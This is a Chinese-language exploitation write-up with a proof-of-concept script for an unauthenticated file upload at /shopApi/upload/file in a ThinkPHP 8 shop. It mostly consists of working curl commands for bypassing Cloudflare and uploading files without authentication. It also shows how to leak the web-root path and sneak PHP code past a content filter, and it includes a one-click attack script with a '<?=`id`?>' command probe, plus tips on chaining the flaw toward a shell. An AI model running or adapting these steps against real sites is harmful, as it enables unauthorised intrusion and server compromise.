# ThinkPHP8 商城 /shopApi/upload/file 未授权任意文件上传

来源：task#6，finding_id=266（file-upload / medium / confirmed）

## 0. 指纹与前提

- 框架：ThinkPHP 8.0.3（同站 `alias[]=forbid-sale` 打 `/index/Api/articleDetail` 可回 500 类型错误页精确报版本）
- 入口：`POST /shopApi/upload/file`（买家端，multipart，字段名 `file`）
- 认证：**无**。不需要 Cookie / token / Authorization / Origin
- 边界：Cloudflare Managed Challenge。`curl --noproxy '*'` 直连源站即可绕过；或用 `/.well-known/..%2f` 前缀（KB: cloudflare-managed-challenge-wellknown-dotdot-encoded-bypass）

## 1. 基线（判接口存在）

```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0' \
  "https://TARGET/shopApi/upload/file"
# HTTP/2 200
# {"code":0,"msg":"未获取到上传的文件对象！","time":...,"data":null}
```

## 2. 未认证上传 + 公开回读

```bash
# 造一个合法 1x1 PNG
printf '\x89PNG\r\n\x1a\n...' > 1x1.png   # 或用 python3/base64 解码任意最小 PNG

curl -sk --noproxy '*' -A 'Mozilla/5.0' \
  -F "file=@1x1.png;type=image/png" \
  "https://TARGET/shopApi/upload/file"
# {"code":1,"msg":"文件上传成功！","data":{"url":"https://TARGET/upload/93/ca32a536da1698ea979f183679af29.png"}}

curl -sk --noproxy '*' -o got.png -w '%{http_code} %{content_type} %{size_download}\n' \
  "https://TARGET/upload/93/ca32a536da1698ea979f183679af29.png"
# 200 image/png 67
md5sum got.png 1x1.png   # 必须一致 → 服务端未重编码
```

存储规则：`/upload/<md5(content)[0:2]>/<md5(content)>.<原后缀>`

## 3. 非图片内容：校验失败但文件留存 + 泄露 web 根绝对路径

```bash
printf 'HELLO_PLAIN' > p.png
curl -sk --noproxy '*' -A 'Mozilla/5.0' \
  -F "file=@p.png;type=image/png" "https://TARGET/shopApi/upload/file"
# {"code":0,"msg":"getimagesize(): Error reading from /www/wwwroot/<项目>/public/upload/59/1cb4903893c99e3982e6cd5f006513.png!"}

curl -sk --noproxy '*' "https://TARGET/upload/59/1cb4903893c99e3982e6cd5f006513.png"
# 200 image/png，正文 HELLO_PLAIN  ← 校验失败的文件没有被删除
```

两件事同时成立：
1. **绝对路径泄露**：`/www/wwwroot/<项目>/public`（宝塔站点惯例布局），可用于猜配置/日志/包含点路径
2. **任意内容静态托管**：只要后缀在白名单内，内容不删不改，等于免费的文件托管点

## 4. 内容安全检查绕过（写 PHP 代码到 .png）

服务端"内容安全检查"只匹配两个字面量：

- `<?php `（注意**带一个空格**）
- `<script language=php>`

所以 `<?= ... ?>` 和 `<?php/* ... */` 都能整段通过：

```bash
{ cat 1x1.png; printf '<?php/*BYP*/echo "BYP_9";?>'; } > x.png
curl -sk --noproxy '*' -A 'Mozilla/5.0' \
  -F "file=@x.png;type=image/png" "https://TARGET/shopApi/upload/file"
# {"code":1,...,"data":{"url":"https://TARGET/upload/bf/7d098dbab0e634933e3673d61363f0.png"}}

curl -sk --noproxy '*' "https://TARGET/upload/bf/7d098dbab0e634933e3673d61363f0.png" | tail -c 40
# <?php/*BYP*/echo "BYP_9";?>     ← 原文保留
```

对照：内容含 `<?php `（带空格）时返回 `{"code":0,"msg":"图片未通过安全检查！"}`，回读 404。

## 5. 后缀白名单：当前无直接执行路径（已证否，别再试）

以下后缀全部返回 `{"code":0,"msg":"文件类型受限，请在后台配置规则！"}`：

```
.php  .phtml  .php5  .phar  .pht  .inc  .user.ini  .htaccess
无后缀 / 尾点            → "文件后缀异常"
x.png.php                → 被拒
x.php.png                → 通过但存为 .png
```

`/upload/xxxx.png/x.php`、`/upload/xxxx.png%00.php` 之类 pathinfo/NUL 变体：一律 404（应用自身 404 页）。

→ 结论：**单靠这个上传点拿不到 shell**。它的定位是"未授权写入 + 内容可控 + 路径泄露"，要找别的环节组合（可写日志/缓存文件被 include、后台配置里能改上传白名单、模板/插件安装点等）。

## 6. 一键脚本

```bash
#!/usr/bin/env bash
# usage: bash shopapi_upload_poc.sh https://TARGET
set -u
T="${1:-https://TARGET}"; T="${T%/}"
C="curl -sk --noproxy * -A Mozilla/5.0 --max-time 30"
D=$(mktemp -d)

echo "[1] 基线"
$C "$T/shopApi/upload/file" -w '\nHTTP=%{http_code}\n'

echo "[2] 合法 PNG"
python3 - "$D/1x1.png" <<'PY'
import base64,sys
open(sys.argv[1],'wb').write(base64.b64decode(
 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg=='))
PY
$C -F "file=@$D/1x1.png;type=image/png" "$T/shopApi/upload/file"; echo

echo "[3] 纯文本 .png → 绝对路径泄露"
printf 'HELLO_PLAIN' > "$D/p.png"
$C -F "file=@$D/p.png;type=image/png" "$T/shopApi/upload/file"; echo

echo "[4] PHP 内容绕过 (<?php/*)"
{ cat "$D/1x1.png"; printf '<?php/*BYP*/echo "BYP_9";?>'; } > "$D/x.png"
$C -F "file=@$D/x.png;type=image/png" "$T/shopApi/upload/file"; echo

echo "[5] 后缀白名单对照（预期全拒）"
for e in php phtml php5 phar pht inc; do
  printf '<?=`id`?>' > "$D/s.$e"
  printf '%-6s -> ' "$e"
  $C -F "file=@$D/s.$e;type=image/png" "$T/shopApi/upload/file"; echo
done
```

## 7. 判据速查

| 现象 | 含义 |
|---|---|
| `{"code":0,"msg":"未获取到上传的文件对象！"}` | 接口存在且未鉴权 |
| `{"code":1,"msg":"文件上传成功！",...url...}` + 回读 200 字节一致 | 未授权写入成立 |
| `getimagesize(): Error reading from /www/...` | 泄露 web 根绝对路径，且文件留存 |
| `图片未通过安全检查！` | 内容命中 `<?php `（带空格）/`<script language=php>`，改 `<?php/*`、`<?=` |
| `文件类型受限，请在后台配置规则！` | 后缀不在白名单，放弃后缀变形 |
| 403 + `cf-mitigated: challenge` | 被 Cloudflare 拦，换直连或 `..%2f` 前缀 |